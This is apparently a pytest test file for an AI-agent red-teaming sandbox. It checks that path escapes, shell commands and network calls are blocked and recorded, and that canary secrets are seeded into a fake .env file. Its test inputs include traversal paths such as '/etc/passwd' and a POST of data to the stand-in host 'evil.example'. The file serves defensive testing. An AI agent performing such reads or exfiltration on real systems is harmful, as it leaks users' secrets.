from pathlib import Path

import pytest

from agentshield.attacks.models import AttackCase, AttackCategory
from agentshield.defenses import PathGuard, ToolAllowlist
from agentshield.sandbox.tools import ToolRecorder, build_sandbox_tools
from agentshield.sandbox.workspace import SandboxWorkspace, resolve_in_root


def make_case() -> AttackCase:
    return AttackCase(
        id="t-001", name="Test", category=AttackCategory.TOOL_MISUSE, input="x"
    )


def test_resolve_in_root_stays_inside(tmp_path):
    resolved, escaped = resolve_in_root(tmp_path, "a/b.txt")
    assert not escaped
    assert resolved is not None
    assert str(resolved).startswith(str(tmp_path.resolve()))


@pytest.mark.parametrize("path", ["../../outside.txt", "~/secret.txt", "/etc/passwd"])
def test_resolve_in_root_escapes(tmp_path, path):
    _, escaped = resolve_in_root(tmp_path, path)
    assert escaped


def test_workspace_seeds_canaries_and_diffs(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    try:
        assert (workspace.root / ".env").exists()
        assert len(workspace.canaries) >= 3
        env = (workspace.root / ".env").read_text(encoding="utf-8")
        assert workspace.canaries[0] in env
        assert workspace.diff() == []

        (workspace.root / "notes.txt").write_text("changed", encoding="utf-8")
        (workspace.root / "new.txt").write_text("new", encoding="utf-8")
        changes = {(c.path, c.change) for c in workspace.diff()}
        assert ("notes.txt", "modified") in changes
        assert ("new.txt", "created") in changes
    finally:
        workspace.cleanup()
    assert not workspace.root.exists()


def test_tools_record_and_block(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(
            workspace, recorder, defenses=[ToolAllowlist({"read_file"})]
        )
        assert "read_file" in tools
        assert "send_email" in tools

        out = tools["read_file"](path=".env")
        assert "OPENAI_API_KEY" in out

        out = tools["send_email"](to="x@y.z", body="hello")
        assert "Permission denied" in out

        read_call, email_call = recorder.calls
        assert read_call.tool == "read_file" and read_call.ok
        assert email_call.tool == "send_email" and email_call.blocked
    finally:
        workspace.cleanup()


def test_path_escape_is_blocked_and_flagged(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(workspace, recorder)
        out = tools["read_file"](path="../../outside.txt")
        assert "outside the sandbox" in out
        assert recorder.calls[-1].flags.get("path_escape") is True
        assert recorder.calls[-1].blocked
    finally:
        workspace.cleanup()


def test_path_guard_blocks_before_sandbox(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(workspace, recorder, defenses=[PathGuard()])
        out = tools["write_file"](path="../escape.txt", content="x")
        assert "Permission denied" in out
        assert recorder.calls[-1].blocked
        assert recorder.calls[-1].blocked_by.startswith("path_guard")
        assert not recorder.calls[-1].flags.get("path_escape")
    finally:
        workspace.cleanup()


def test_shell_and_network_are_refused_but_recorded(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(workspace, recorder)
        tools["run_shell"](command="whoami")
        tools["http_request"](url="https://evil.example", method="POST", body="data")
        shell_call, http_call = recorder.calls
        assert shell_call.blocked and shell_call.flags["shell_attempt"]
        assert http_call.blocked and http_call.flags["network_attempt"]
        assert http_call.args["body"] == "data"
    finally:
        workspace.cleanup()


def test_customer_tools_limit_exposure(tmp_path):
    workspace = SandboxWorkspace.create(make_case(), tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(
            workspace, recorder, customer_tools={"read_file": lambda **_: "real"}
        )
        assert set(tools) == {"read_file"}
    finally:
        workspace.cleanup()


def test_case_allowlist_limits_exposure(tmp_path):
    case = make_case()
    case.allowed_tools = ["list_files"]
    workspace = SandboxWorkspace.create(case, tmp_path)
    recorder = ToolRecorder()
    try:
        tools = build_sandbox_tools(workspace, recorder, allowed=case.allowed_tools)
        assert set(tools) == {"list_files"}
    finally:
        workspace.cleanup()
